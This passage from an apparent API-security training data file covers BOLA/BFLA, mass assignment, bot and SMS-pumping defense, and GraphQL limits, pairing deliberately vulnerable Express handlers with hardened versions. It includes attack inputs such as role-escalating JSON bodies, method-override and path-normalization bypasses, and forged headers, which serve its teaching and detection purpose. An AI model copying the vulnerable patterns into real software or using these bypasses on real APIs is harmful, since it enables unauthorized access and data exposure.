          "Setting `SET LOCAL app.current_org_id = 'org_a'` lets PostgreSQL RLS filter out `org_b` rows even if a developer forgets `AND org_id = $2`.",
      },
    ],
    practicalExample: {
      title: "BOLA/BFLA Vulnerable Express Routes vs. Tenant-Scoped Query & Role Guard",
      scenario:
        "A SaaS ticketing API lets users fetch tickets by ID and admins export all tenant users, but lacks ownership scoping and role checks.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "tickets-vulnerable.ts",
        code: `import express from "express";
const app = express();

// Vulnerable 1 (BOLA / API1): checks auth, never verifies ticket belongs to req.user.orgId
app.get("/api/tickets/:id", requireAuth, async (req, res) => {
  const ticket = await db.tickets.findUnique({ where: { id: req.params.id } });
  return res.json(ticket);
});

// Vulnerable 2 (BFLA / API5): admin export route missing requireRole("admin")
app.delete("/api/orgs/:orgId/users/:userId", requireAuth, async (req, res) => {
  await db.users.delete({ where: { id: req.params.userId } });
  return res.status(204).end();
});`,
        annotation:
          "Any logged-in user can read arbitrary tenants' tickets and delete users in other organizations.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "tickets-hardened.ts",
        code: `import express from "express";
const app = express();

function requireRole(...roles: string[]) {
  return (req: express.Request, res: express.Response, next: express.NextFunction) => {
    if (!req.user || !roles.includes(req.user.role)) {
      return res.status(403).json({ error: "Forbidden" });
    }
    next();
  };
}

// Hardened 1: tenant ownership derived solely from verified session token (req.user.orgId)
app.get("/api/tickets/:id", requireAuth, async (req, res) => {
  const ticket = await db.tickets.findFirst({
    where: { id: req.params.id, orgId: req.user.orgId },
  });
  if (!ticket) return res.status(404).json({ error: "Not found" });
  return res.json(ticket);
});

// Hardened 2: explicit role guard + tenant-scoped deletion
app.delete("/api/users/:userId", requireAuth, requireRole("admin"), async (req, res) => {
  const deleted = await db.users.deleteMany({
    where: { id: req.params.userId, orgId: req.user.orgId },
  });
  if (deleted.count === 0) return res.status(404).json({ error: "Not found" });
  return res.status(204).end();
});`,
        annotation:
          "Derives orgId exclusively from req.user (never URL params), scopes every query by orgId, and enforces requireRole('admin') on privileged actions.",
      },
      walkthrough: [
        "In `tickets-vulnerable.ts`, `requireAuth` confirms a valid JWT, but `findUnique` looks up by `id` alone, leaking other organizations' tickets.",
        "In `tickets-hardened.ts`, `GET /api/tickets/:id` filters by both `id` and `req.user.orgId`, returning HTTP 404 so attackers cannot confirm whether an external ID exists.",
        "The `DELETE` route removes the client-supplied `:orgId` path parameter, applies `requireRole('admin')`, and binds deletion strictly to the admin's own organization.",
        "Backstop controller predicates with PostgreSQL Row-Level Security (`SET LOCAL app.current_org_id`) and run cross-tenant CI tests asserting HTTP 403/404 for every endpoint.",
      ],
    },
    caveats: [
      {
        title: "UUIDs Do Not Fix BOLA",
        detail:
          "Relying on UUIDv4 instead of authorization checks ('security by obscurity') fails whenever UUIDs leak in Referer headers, shared links, audit logs, or GraphQL edge lists.",
        example:
          "Once a customer shares a support screenshot containing `/api/tickets/9b1deb4d-...`, any authenticated account can open it if ownership is unchecked.",
      },
      {
        title: "Returning 403 vs 404 Leaks Existence",
        detail:
          "Returning 403 Forbidden for another tenant's ID and 404 Not Found for nonexistent IDs acts as an existence oracle; prefer consistent 404 responses for unauthorized object lookups.",
        example:
          "Responding `403` for valid foreign IDs and `404` for unused IDs lets a caller enumerate which customer accounts exist.",
      },
      {
        title: "Middleware Ordering and Path Normalization Bypasses",
        detail:
          "Spring/Nginx path differences such as '/api/admin;/users' or '/api/Admin/users' can bypass case-sensitive URL prefix checks while still matching backend controllers.",
        example:
          "A proxy blocking lowercase `/api/admin/*` can pass `/api/Admin/users` through to a case-insensitive backend router.",
      },
    ],
    edgeCases: [
      {
        title: "HTTP Method Override & HEAD Bypassing BFLA Guards",
        scenario:
          "A proxy blocks 'DELETE /api/users/5' for non-admins, yet the backend framework honors 'POST /api/users/5' with header 'X-HTTP-Method-Override: DELETE' or executes GET logic on HEAD requests.",
        mitigation:
          "Disable X-HTTP-Method-Override unless explicitly required, and attach authorization checks at the controller/handler action level rather than URL regex filters.",
        example:
          "Sending `POST /api/users/5` with `X-HTTP-Method-Override: DELETE` slips past a gateway rule that only guards literal `DELETE` requests.",
      },
      {
        title: "Indirect BOLA via Nested Child IDs",
        scenario:
          "An API verifies ownership of `/projects/:projectId`, yet accepts `attachmentId` inside the JSON body (`{ \"attachmentId\": 999 }`) and links another tenant's private file into the attacker's project.",
        mitigation:
          "Validate tenant ownership for every referenced primary and foreign key ID in path, query, and body parameters.",
        example:
          "Authorizing `projectId: 10` does not protect `POST /projects/10/files` when `{ \"attachmentId\": 999 }` belongs to another tenant.",
      },
      {
        title: "Batch Export & GraphQL Global Node ID BOLA",
        scenario:
          "Single-record `GET /api/tickets/:id` enforces `orgId`, yet `POST /api/tickets/export` accepts `{ \"ids\": [101, 999] }` or a GraphQL `node(id: ...)` resolver fetches objects by global ID without repeating the tenant filter.",
        mitigation:
          "Push tenant scoping into the repository layer and PostgreSQL RLS so single, batch, export, and GraphQL resolvers inherit identical ownership checks.",
        example:
          "Passing `{ \"ids\": [101, 999] }` to `POST /api/tickets/export` returns tenant B's ticket `999` if the export query uses `WHERE id = ANY($1)` without `org_id`.",
      },
    ],
    detection: [
      {
        source: "API gateway / reverse proxy logs",
        signal:
          "Single authenticated user probing >=20 sequential or distinct resource IDs that return HTTP 403/404 within 5 minutes, or non-admin tokens calling `/admin/*` paths or `DELETE`/`PATCH` verbs.",
        example:
          "`userId=u_712 route=/api/tickets/:id distinct_ids=34 status_404=34 window=2m` signals automated BOLA ID enumeration.",
      },
      {
        source: "Application authorization audit logs",
        signal:
          "Denied access events recording `actorId`, `actorOrgId`, and cross-tenant target IDs, plus any request carrying `X-HTTP-Method-Override` or `X-Original-URL` headers.",
        example:
          "`event=authz_denied actor=u_712 actor_org=org_a action=DELETE route=/api/users/42 override_hdr=DELETE` captures a BFLA probe.",
      },
      {
        source: "CI integration & contract test logs",
        signal:
          "Automated multi-tenant authorization matrix failures when a new route lacks a role guard or returns HTTP 200 to a second tenant's session token.",
        example:
          "`FAIL authz.spec.ts: GET /api/tickets/export expected 404 for tenantB token, received 200` blocks a BOLA regression in CI.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run crAPI or OWASP Juice Shop locally in Docker with Burp Suite Autorize configured with two tenant sessions and an unauthenticated profile to audit every REST and GraphQL route.",
      tools: ["Burp Suite Autorize", "OWASP ZAP", "Postman / Bruno", "PostgreSQL RLS"],
      verificationSteps: [
        "Configure Autorize with User B's cookie/JWT while browsing all features as User A; inspect every 'Bypassed!' flag.",
        "Replay admin actions (`POST`/`PUT`/`PATCH`/`DELETE`) using a standard user token and test `X-HTTP-Method-Override` headers.",
        "Write automated integration tests asserting HTTP 403/404 for cross-tenant IDs on every endpoint in CI.",
        "Submit a secondary tenant's object IDs inside batch export arrays and nested foreign-key body fields (`attachmentId`, `orgId`) and confirm HTTP 404/403 with zero leaked rows.",
      ],
    },
    relatedIds: [23, 25, 28, 30, 83],
  },
  {
    id: 25,
    slug: "25-bopla-mass-assignment-protection",
    stageId: 1,
    title: "BOPLA / Mass Assignment Protection (API3)",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Stop attackers from reading hidden fields or writing protected fields like isAdmin or balance. Enforce per-role DTO allowlists on both reads and writes.",
    mentalModel:
      "BOPLA (Broken Object Property Level Authorization) covers two failures with one root cause. The API binds raw database objects straight to request and response objects. On writes, passing the raw request body into ORM create or update calls lets an attacker set fields like role, isVerified, or credits. On reads, serializing the full ORM object leaks internal columns like passwordHash, mfaSecret, or moderation notes. The UI never shows them, but the JSON response still contains them. Fix both with a DTO allowlist per role, so only listed fields are read and written.",
    instantExamples: {
      small:
        "Sending `{\"displayName\":\"Alex\",\"role\":\"admin\"}` to `PATCH /api/me` escalates privileges when `req.body` is passed straight into `prisma.user.update()`.",
      tricky:
        "Picking `{ name: req.body.name, address: req.body.address }` still allows `{\"address\":{\"update\":{\"verified\":true}}}` to mutate nested Prisma relations unless `address` has its own `.strict()` schema.",
    },
    standards: [
      "OWASP API Security Top 10 API3:2023 Broken Object Property Level Authorization",
      "OWASP Top 10:2025 A01 Broken Access Control",
      "OWASP ASVS 5.0 V8 Authorization",
      "CWE-915 Improperly Controlled Modification of Dynamically-Determined Object Attributes",
    ],
    subtopics: [
      {
        title: "Write-Side Mass Assignment Defense via Input DTOs",
        explanation:
          "Accepting arbitrary JSON fields into ORM updates (`User.update(req.body)`) allows privilege escalation (`{\"role\":\"admin\"}`) or financial tampering (`{\"discount\":100}`). Strict Data Transfer Objects (DTOs) parsed through Zod, Pydantic, or TypeScript class-validator drop or reject unpermitted properties before database interaction.",
        keyMechanism:
          "Pick only explicit user-editable fields into an allowlisted DTO and reject unexpected properties with strict schema parsing.",
        example:
          "Parsing `req.body` through `UpdateSelfSchema.strict()` rejects `{\"role\":\"admin\"}` with HTTP 400 before the database layer is called.",
      },
      {
        title: "Read-Side Property Filtering (Excessive Data Exposure)",
        explanation:
          "Returning `res.json(user)` from a database query frequently leaks password hashes, internal flags, or PII of other users in comments/orders. APIs must project explicit response schemas per caller role rather than relying on frontend components to hide fields.",
        keyMechanism:
          "Define explicit output serializer schemas (e.g., PublicProfileDTO vs SelfProfileDTO) and select only required columns at the database layer.",
        example:
          "Passing `select: SELF_PUBLIC_SELECT` to Prisma ensures `passwordHash` and `mfaSecret` are never queried or serialized in JSON.",
      },
      {
        title: "Role-Based & State-Based Property Authorization",
        explanation:
          "Different roles and lifecycle states permit different fields: an admin can modify 'planTier', whereas a standard user can only edit 'displayName', and an invoice amount becomes immutable once status reaches 'paid'. Enforce property-level checks dynamically per role and state.",
        keyMechanism:
          "Select distinct input/output schemas mapped to the caller's verified role and resource state.",
        example:
          "Binding `UserPatchSchema` for members and `AdminPatchSchema` for admins prevents standard accounts from editing `planTier` or paid invoice totals.",
      },
      {
        title: "Disabling Auto-Binding on Nested Relations",
        explanation:
          "ORMs like Prisma, Rails ActiveRecord, Mongoose, and Spring Data support nested writes (`{\"organization\": {\"plan\": \"enterprise\"}}`). Without strict field whitelisting on nested schemas, attackers modify parent or sibling tables through a child endpoint.",
        keyMechanism:
          "Disallow nested ORM relation payloads from untrusted JSON unless validated by dedicated nested schemas.",
        example:
          "Rejecting nested `organization` objects on `PATCH /api/me` blocks callers from modifying parent tenant records through a profile update.",
      },
    ],
    practicalExample: {
      title: "Explicit Read/Write DTO Projection with Zod and Prisma",
      scenario:
        "A user profile endpoint originally passed req.body directly to Prisma update and returned the entire User database row.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "profile-vulnerable.ts",
        code: `import express from "express";
const app = express();

app.patch("/api/me", requireAuth, async (req, res) => {
  // Vulnerable 1 (Mass Assignment): req.body can include { role: "admin", emailVerified: true }
  // Vulnerable 2 (Excessive Data Exposure): returns passwordHash and mfaSecret in JSON
  const updated = await prisma.user.update({
    where: { id: req.user.id },
    data: req.body,
  });
  return res.json(updated);
});`,
        annotation:
          "Forwards unvalidated req.body directly into Prisma data and returns the entire database model.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "profile-hardened.ts",
        code: `import express from "express";
import { z } from "zod";

const app = express();

// Explicit write allowlist for standard users
const UpdateSelfSchema = z
  .object({
    displayName: z.string().min(1).max(80).optional(),
    timezone: z.string().max(64).optional(),
  })
  .strict();

// Explicit read projection (never fetches or returns secrets)
const SELF_PUBLIC_SELECT = {
  id: true,
  email: true,
  displayName: true,
  timezone: true,
  role: true,
} as const;

app.patch("/api/me", requireAuth, async (req, res) => {
  const parsed = UpdateSelfSchema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid or disallowed properties" });
  }

  const updated = await prisma.user.update({
    where: { id: req.user.id },
    data: parsed.data,
    select: SELF_PUBLIC_SELECT,
  });
  return res.json(updated);
});`,
        annotation:
          "Uses Zod .strict() to reject unpermitted write fields like 'role' and Prisma select projection to prevent leaking passwordHash or mfaSecret.",
      },
      walkthrough: [
        "In `profile-vulnerable.ts`, sending `{\"role\":\"admin\",\"credits\":99999}` updates privileged columns and returns sensitive secrets in the response.",
        "In `profile-hardened.ts`, `UpdateSelfSchema.strict()` rejects any key outside `displayName` and `timezone` with HTTP 400.",
        "Prisma's `select` clause fetches and serializes only `SELF_PUBLIC_SELECT` columns, ensuring `passwordHash` and `mfaSecret` never leave the database.",
        "Verify by sending `PATCH /api/me` with `{ \"displayName\": \"Alex\", \"role\": \"admin\" }` to both versions; the hardened handler returns HTTP 400 and leaves `role` unchanged.",
      ],
    },
    caveats: [
      {
        title: "Schema Strip Mode vs Strict Rejection",
        detail:
          "Default Zod or class-validator modes silently strip unknown keys instead of returning 400; while stripping protects writes, strict rejection makes automated abuse attempts observable in logs.",
        example:
          "Calling `z.object({ displayName: z.string() }).strict()` returns `400` and logs the attempt when `isAdmin: true` is sent, instead of discarding it silently.",
      },
      {
        title: "GraphQL Introspection Exposes Hidden Fields",
        detail:
          "GraphQL resolvers sharing a single User type across public and private queries often expose fields like internalNotes or email unless field-level authorization checks run inside each resolver.",
        example:
          "Reusing one `User` GraphQL type for both public comment authors and `/me` exposes `author { email internalNotes }` to every viewer.",
      },
      {
        title: "Schema Evolution Leaks New Columns Under Denylist Omission",
        detail:
          "Endpoints that serialize ORM entities with denylists (`omit: ['passwordHash']`) automatically expose newly added sensitive columns such as `mfaRecoveryCodes` or `stripeCustomerId`; always use explicit allowlist projections.",
        example:
          "Adding a `mfaRecoveryCodes` column in a later migration immediately leaks it in API responses when endpoints use `omit` instead of `select`.",
      },
    ],
    edgeCases: [
      {
        title: "Nested Relation Overwrite via ORM Connect/Update",
        scenario:
          "A developer whitelists top-level keys manually via spread (`{ name: req.body.name, address: req.body.address }`) without validating `address`, allowing Prisma nested `{ address: { update: { ... } } }` injection.",
        mitigation:
          "Validate every nested object recursively with explicit schemas rather than shallow top-level destructuring.",
        example:
          "Passing `{\"address\":{\"update\":{\"verified\":true}}}` slips past shallow top-level picking unless `address` itself is parsed by a strict nested DTO.",
      },
      {
        title: "JSON Merge Patch (RFC 7396) & Spread Defaults",
        scenario:
          "Doing `Object.assign(existingUser, req.body)` or `{ ...existingUser, ...req.body }` overwrites immutable fields (`id`, `orgId`, `isAdmin`) before validation runs.",
        mitigation:
          "Parse untrusted input into a dedicated DTO first and copy only allowlisted fields onto the domain entity.",
        example:
          "Evaluating `{ ...existingUser, ...req.body }` lets `{\"orgId\":\"org_victim\"}` overwrite the trusted tenant field before `save()`.",
      },
      {
        title: "Content-Type & Request-Bag Merging Bypassing DTO Validation",
        scenario:
          "Middleware merges `req.query` and `req.body` or accepts `application/x-www-form-urlencoded` (`user[role]=admin`) on a route whose JSON schema validator only inspects `application/json` payloads.",
        mitigation:
          "Enforce `Content-Type: application/json` strictly on JSON endpoints and pass only the schema-parsed DTO object into ORM calls.",
        example:
          "Submitting `Content-Type: application/x-www-form-urlencoded` with `role=admin` bypasses a JSON-only schema middleware unless unsupported content types return `415`.",
      },
    ],
    detection: [
      {
        source: "Application validation logs",
        signal:
          "Spikes in HTTP 400 schema rejections citing privileged or internal property names (`role`, `isAdmin`, `permissions`, `balance`, `orgId`, `emailVerified`) from authenticated clients.",
        example:
          "`route=/api/me status=400 reason=unrecognized_keys fields=[\"role\",\"emailVerified\"] userId=u_519` alerts on mass-assignment probing.",
      },
      {
        source: "Database audit / CDC logs",
        signal:
          "Modifications to sensitive columns (`role`, `plan_tier`, `credits`, `email_verified`) originating from non-admin API handlers or standard user sessions.",
        example:
          "`table=users col=role old=member new=admin handler=PATCH_/api/me severity=critical` catches unauthorized privilege column writes.",
      },
      {
        source: "CI OpenAPI & response contract tests",
        signal:
          "Automated serializer tests alerting when any public or self-profile response contains restricted fields (`passwordHash`, `mfaSecret`, `internalNotes`) or undeclared OpenAPI properties.",
        example:
          "`FAIL contract.test.ts: GET /api/me returned undeclared sensitive key 'mfaRecoveryCodes'` stops read-side BOPLA regressions before deploy.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Audit an OpenAPI spec and a local Express/FastAPI app in Docker to identify write-side mass assignment and read-side over-exposure, then enforce DTOs across all endpoints.",
      tools: ["Burp Suite Param Miner", "OWASP ZAP", "Zod / Pydantic", "Semgrep"],
      verificationSteps: [
        "Inspect `GET` responses on user, order, and team endpoints for unrendered fields like `internalFlags`, tokens, or other users' emails.",
        "Fuzz `PATCH`/`PUT`/`POST` bodies with privileged property names (`role`, `isAdmin`, `is_staff`, `balance`, `verified`) discovered from `GET` payloads.",
        "Confirm strict DTO validation returns HTTP 400 on extra fields and response schemas omit sensitive columns.",
        "Send nested ORM relation payloads (`{ \"organization\": { \"update\": { \"plan\": \"enterprise\" } } }`) and form-encoded bodies against the hardened endpoint and verify HTTP 400/415 rejection.",
      ],
    },
    relatedIds: [5, 19, 24, 27],
  },
  {
    id: 26,
    slug: "26-sensitive-business-flow-anti-automation",
    stageId: 1,
    title: "Sensitive Business Flow & Anti-Automation Defense (API6)",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Stop bots from abusing key business flows: ticket scalping, credential stuffing, referral fraud, and SMS pumping. Use stateful flow checks, CAPTCHA, device fingerprinting, behavior analysis, and extra friction when risk is high.",
    mentalModel:
      "An API can have zero injection bugs and still lose money. Attackers automate legitimate flows and run them faster or in a different order than humans do. They scalp limited stock, farm referral bonuses, burn SMS one-time-password budgets (SMS pumping), or test stolen passwords at scale. OWASP API6:2023 asks defenders to protect the business flow itself. Static, per-request checks are not enough. The fix is stateful tracking of where a user is in the flow, identity and behavior telemetry across many signals, and adaptive step-up friction such as CAPTCHA or proof-of-work only when risk rises.",
    instantExamples: {
      small:
        "A bot rotating across proxy IPs calls `POST /api/auth/send-otp` thousands of times, bypassing a per-IP rate limit and draining the SMS budget.",
      tricky:
        "Sending `+15550199` and `+1 (555) 0199` splits per-phone quota buckets when rate limiting runs before canonical E.164 normalization.",
    },
    standards: [
      "OWASP API Security Top 10 API6:2023 Unrestricted Access to Sensitive Business Flows",
      "OWASP Top 10:2025 A06 Insecure Design",
      "OWASP Automated Threats to Web Applications (OAT)",
    ],
    subtopics: [
      {
        title: "Identifying High-Value Sensitive Business Flows",
        explanation:
          "Not every endpoint carries equal automation risk. High-risk flows include account registration, login/password reset, SMS/email OTP dispatch, limited-edition checkout, coupon redemption, ticket reservation, and referral rewards.",
        keyMechanism:
          "Tag sensitive flows in API specifications and attach adaptive anti-automation policies at the gateway and business-logic layers.",
        example:
          "Marking `/api/auth/send-otp` and `/api/checkout/confirm` with `x-sensitive-flow: true` in OpenAPI binds them automatically to gateway bot policies.",
      },
      {
        title: "Stateful Workflow Integrity & Step Skipping",
        explanation:
          "Bots routinely skip UI steps, calling POST /api/checkout/confirm directly without acquiring a cart reservation token or passing prerequisite verification steps. Server-side state machines must cryptographically verify step completion.",
        keyMechanism:
          "Issue single-use signed workflow tokens (tied to user/session) confirming Step N completed before Step N+1 executes.",
        example:
          "Calling `POST /api/checkout/confirm` without a server-issued signed cart-hold token fails with HTTP 403 instead of bypassing inventory queuing.",
      },
      {
        title: "Multi-Signal Rate Limiting Beyond Source IP",
        explanation:
          "Residential proxy botnets rotate thousands of IPs per minute, making IP-only limits ineffective. Effective throttling keys on multiple dimensions simultaneously: user ID, account email/phone, device fingerprint, ASN/subnet, and JA4 TLS fingerprint.",
        keyMechanism:
          "Combine sliding-window limits across account identifier, phone prefix (anti-SMS pumping), JA4 client fingerprint, and IP subnet.",
        example:
          "Keying Redis sliding windows on `otp:phone`, `otp:subnet`, and `otp:ja4` simultaneously stops both single-target floods and rotating-IP automation.",
      },
      {
        title: "Adaptive Step-Up Friction & Proof-of-Human Challenges",
        explanation:
          "Rather than blocking or irritating every user with CAPTCHAs, risk engines score telemetry (headless browser artifacts, impossible velocity, disposable emails) and trigger Turnstile/WebAuthn step-up verification or queuing only on anomalous traffic.",
        keyMechanism:
          "Bind human-verification tokens to a single action, IP/session, and short TTL, verifying them server-side and invalidating after one use.",
        example:
          "Requiring a verified Turnstile token with `action === 'send_otp'` and burning its nonce in Redis stops both missing-challenge and replayed-token abuse.",
      },
    ],
    practicalExample: {
      title: "Multi-Dimensional Anti-Automation Guard for OTP Dispatch",
      scenario:
        "An API endpoint sends SMS OTP codes without multi-key rate limits or server-side Turnstile verification, leaving it exposed to SMS toll-fraud pumping and automated account creation.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "otp-vulnerable.ts",
        code: `import express from "express";
const app = express();

// Vulnerable: relies solely on client UI cooldown and per-IP rate limit
app.post("/api/auth/send-otp", ipRateLimit(100), async (req, res) => {
  const { phone } = req.body;
  // Rotating proxy botnet sends 10,000 requests across 10,000 IPs to premium-rate numbers
  await smsProvider.sendOtp(phone);
  res.json({ sent: true });
});`,
        annotation:
          "Per-IP rate limiting fails against distributed proxy pools and lets attackers burn SMS budget or brute-force OTPs.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "otp-hardened.ts",
        code: `import express from "express";
const app = express();

app.post("/api/auth/send-otp", async (req, res) => {
  const { phone, challengeToken, idempotencyKey } = req.body ?? {};
  if (
    typeof phone !== "string" ||
    typeof challengeToken !== "string" ||
    typeof idempotencyKey !== "string" ||
    idempotencyKey.length < 16
  ) {
    return res.status(400).json({ error: "Invalid OTP request payload" });
  }
  const normalizedPhone = normalizeE164(phone);

  // 1. Verify single-use proof-of-human token server-side
  const challengeOk = await verifyTurnstileOnce(challengeToken, req.ip);
  if (!challengeOk) {
    return res.status(403).json({ error: "Human verification failed" });
  }

  // 2. Multi-dimensional sliding-window quotas (phone, /24 IPv4 or /64 IPv6 prefix, edge-set JA4)
  const phoneAllowed = await redisLimiter.consume(\`otp:phone:\${normalizedPhone}\`, 3, 900);
  const subnetAllowed = await redisLimiter.consume(\`otp:subnet:\${networkPrefix(req.ip)}\`, 20, 900);
  const ja4Allowed = await redisLimiter.consume(\`otp:ja4:\${req.headers["x-ja4"] ?? "none"}\`, 15, 900);

  if (!phoneAllowed || !subnetAllowed || !ja4Allowed) {
    return res.status(429).json({ error: "Too many verification requests" });
  }

  // 3. Enforce single-use idempotency to stop concurrent bursts
  const locked = await redis.set(\`otp:lock:\${idempotencyKey}\`, "1", "EX", 60, "NX");
  if (!locked) return res.status(409).json({ error: "Duplicate request" });

  await smsProvider.sendOtp(normalizedPhone);
  res.json({ sent: true });
});`,
        annotation:
          "Validates required inputs and idempotencyKey length, enforces single-use human verification, normalizes E.164 numbers, applies IPv4/IPv6-aware multi-dimensional Redis quotas, and deduplicates bursts atomically.",
      },
      walkthrough: [
        "Validate `phone`, `challengeToken`, and `idempotencyKey` first so an omitted `idempotencyKey` cannot acquire a shared `otp:lock:undefined` key and block other users.",
        "Normalize the phone number to canonical E.164 format so `+15550199` and `+1 (555) 0199` map to the exact same rate-limit bucket.",
        "Verify the proof-of-human token server-side with the provider API and burn it immediately to prevent replay.",
        "Evaluate independent quotas across normalized phone, IPv4 `/24` or IPv6 `/64` prefix, and edge-injected `x-ja4` (stripped from untrusted client headers at the proxy) before triggering paid SMS delivery.",
      ],
    },
    caveats: [
      {
        title: "Non-Canonical Inputs Split Rate-Limit Buckets",
        detail:
          "Attacking 'User@Example.com' vs 'user+1@example.com' or '+1-555-1234' vs '+15551234' bypasses per-identifier limits if canonicalization occurs after rate limiting.",
        example:
          "Submitting `Alice@example.com` and `alice@example.com` creates two separate Redis keys unless email addresses are lowercased before throttling.",
      },
      {
        title: "IP Headers Can Be Spoofed If Misconfigured",
        detail:
          "Reading X-Forwarded-For directly without stripping untrusted client headers lets bots bypass IP rate limits by adding 'X-Forwarded-For: 1.2.3.4' on each request.",
        example:
          "Rotating a forged `X-Forwarded-For` header resets a naive per-IP counter on every call unless the limiter reads only the trusted proxy peer IP.",
      },
      {
        title: "Shared NATs, Corporate VPNs & Accessibility False Positives",
        detail:
          "Aggressive subnet blocks and visual CAPTCHAs lock out carrier CGNAT users, campus networks, and assistive-technology users; apply risk-tiered step-up challenges (non-interactive Turnstile or passkeys) before hard blocks.",
        example:
          "A strict `/24` IPv4 hard ban on `/login` blocks hundreds of legitimate mobile users sharing one carrier NAT gateway.",
      },
    ],
    edgeCases: [
      {
        title: "CAPTCHA Token Replay Across Endpoints",
        scenario:
          "A bot solves one Turnstile challenge on `/signup` and replays the same token 50 times against `/send-otp` because the backend validates token signature without checking `action` or burning the token.",
        mitigation:
          "Verify the expected `action` and `hostname` fields in challenge verification responses and enforce single-use token tracking in Redis.",
        example:
          "Reusing a challenge token minted for `action: 'signup'` on `POST /api/auth/send-otp` succeeds unless the server checks `action` and burns the token.",
      },
      {
        title: "GraphQL Batching / Aliasing Multiplying Requests",
        scenario:
          "A single HTTP POST to `/graphql` contains 100 `login` or `redeemCoupon` mutations aliased as `a1: login(...) a2: login(...)`, bypassing an HTTP-request-per-minute rate limiter.",
        mitigation:
          "Rate limit inside the business resolver per mutation invocation and cap GraphQL query aliases/batch array size at the gateway.",
        example:
          "Packing 50 aliased `redeemCoupon` mutations into one HTTP POST counts as 1 gateway request unless throttling runs inside the resolver.",
      },
      {
        title: "SMS Toll-Fraud Pumping Across Sequential Prefix Ranges",
        scenario:
          "Bots send one OTP request each to thousands of sequential numbers in a high-cost country dialing prefix, bypassing per-phone-number rate limits while draining SMS budgets.",
        mitigation:
          "Enforce per-country/prefix velocity caps, require a verified proof-of-human token before SMS dispatch, and block unapproved dialing prefixes at the SMS gateway.",
        example:
          "Sending 1 OTP each to `+9990001` through `+9995000` stays under a per-number cap of 3 while triggering a per-prefix velocity circuit breaker.",
      },
    ],
    detection: [
      {
        source: "API gateway / bot-management telemetry",
        signal:
          "Spikes in proof-of-human verification failures, automated JA4 TLS fingerprints, or distributed residential-ASN bursts hitting `/send-otp`, `/signup`, or `/checkout`.",
        example:
          "`route=/api/auth/send-otp ja4=t13d1516h2_8daaf6152771_b0da82dd1658 distinct_ips=180 challenge_fail_rate=96%` exposes a distributed botnet.",
      },
      {
        source: "Application & Redis limiter metrics",
        signal:
          "Elevated HTTP 429 rates on sensitive business flows or OTP verification-to-send conversion dropping below 15% (strong indicator of SMS pumping).",
        example:
          "`metric=otp_verify_ratio sent_15m=1200 verified_15m=48 ratio=4.0% threshold=15%` flags active SMS pumping.",
      },
      {
        source: "SMS provider & billing alerts",
        signal:
          "Real-time spend or outbound message volume anomaly by country dialing prefix exceeding rolling 7-day baselines.",
        example:
          "`provider=twilio prefix=+882 count_1h=950 baseline_7d=3 cost_usd=285 action=auto_block_prefix` halts toll fraud early.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Implement a multi-dimensional Redis sliding-window limiter and stateful workflow token for a local Docker checkout/OTP demo app, then test against IP-header spoofing and GraphQL alias batching.",
      tools: ["Redis", "Burp Intruder", "k6", "Cloudflare Turnstile"],
      verificationSteps: [
        "Send requests rotating `X-Forwarded-For` values and verify the limiter uses the trusted edge client IP and account identifier.",
        "Attempt to replay a verified challenge token twice and confirm the second request fails with HTTP 403.",
        "Submit non-canonical email/phone variations (`+1 (555)...`) and confirm they hit the same normalized quota bucket.",
        "Send requests with an omitted `idempotencyKey` and sequential numbers in one prefix against a local mock-SMS sink, verifying HTTP 400/429 rejection before any SMS is queued.",
      ],
    },
    relatedIds: [23, 27, 48, 63],
  },
  {
    id: 27,
    slug: "27-api-quota-graphql-depth-schema-validation",
    stageId: 1,
    title: "API Quota Enforcement, GraphQL Depth Limits & Schema Validation",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Prevent denial-of-service and unexpected bills (API4) plus unsafe use of third-party APIs (API10). Set per-user rate limits, cap page sizes, limit GraphQL query depth, and validate inputs against OpenAPI or JSON schemas.",
    mentalModel:
      "One API call can trigger heavy CPU work, big database joins, or metered third-party charges such as LLM (large language model) billing. Without hard ceilings this becomes API4: attackers send huge page sizes (`?limit=9999999`), deeply nested GraphQL queries, or giant files and regexes to cause denial-of-service or denial of wallet. Set limits per user, not just globally, and cap pagination, query depth, payload size, and parser complexity. API10 adds a second rule: data that arrives from third-party webhooks or partner APIs is untrusted input. Validate it against a strict schema before it enters any internal sink.",
    instantExamples: {
      small:
        "Sending `?limit=5000000` or a 6-level circular GraphQL query exhausts worker RAM and DB connections in a single HTTP request.",
      tricky:
        "Enforcing `depthLimit(5)` alone still passes a flat depth-2 GraphQL query with 500 aliased expensive resolvers or a batched JSON array of 50 operations.",
    },
    standards: [
      "OWASP API Security Top 10 API4:2023 Unrestricted Resource Consumption",
      "OWASP API Security Top 10 API10:2023 Unsafe Consumption of APIs",
      "OWASP ASVS 5.0 V4 API and Web Service",
      "CWE-770 Allocation of Resources Without Limits or Throttling",
    ],
    subtopics: [
      {
        title: "Pagination Bounds & Response Size Caps",
        explanation:
          "Accepting arbitrary `limit`, `pageSize`, or `export` ranges lets one query dump millions of rows, exhausting ORM memory and database I/O. Enforce small upper bounds (e.g., max 100), prefer cursor-based pagination over deep OFFSET scans, and enforce request body size limits at the edge.",
        keyMechanism:
          "Clamp pagination limits server-side (Math.min(limit, 100)) and reject oversized payloads before JSON parsing.",
        example:
          "Clamping `limit` to `1..100` and setting `express.json({ limit: '100kb' })` stops a single `?limit=999999` call from loading a million rows.",
      },
      {
        title: "GraphQL Depth, Complexity & Alias Bounds",
        explanation:
          "GraphQL schemas with circular relationships (`user { friends { friends { ... } } }`) allow exponential query expansion inside a single HTTP POST. Defense requires maximum query depth, static cost/complexity analysis (scoring list multipliers), alias caps, and disabling introspection in production.",
        keyMechanism:
          "Enforce validation rules (depth limit <= 6, query complexity budget, alias limit <= 10) and persisted queries (APQ allowlists) before execution.",
        example:
          "Running `depthLimit(5)` and `createComplexityLimitRule(1000)` rejects exponential `friends { friends { ... } }` ASTs before any resolver touches the database.",
      },
      {
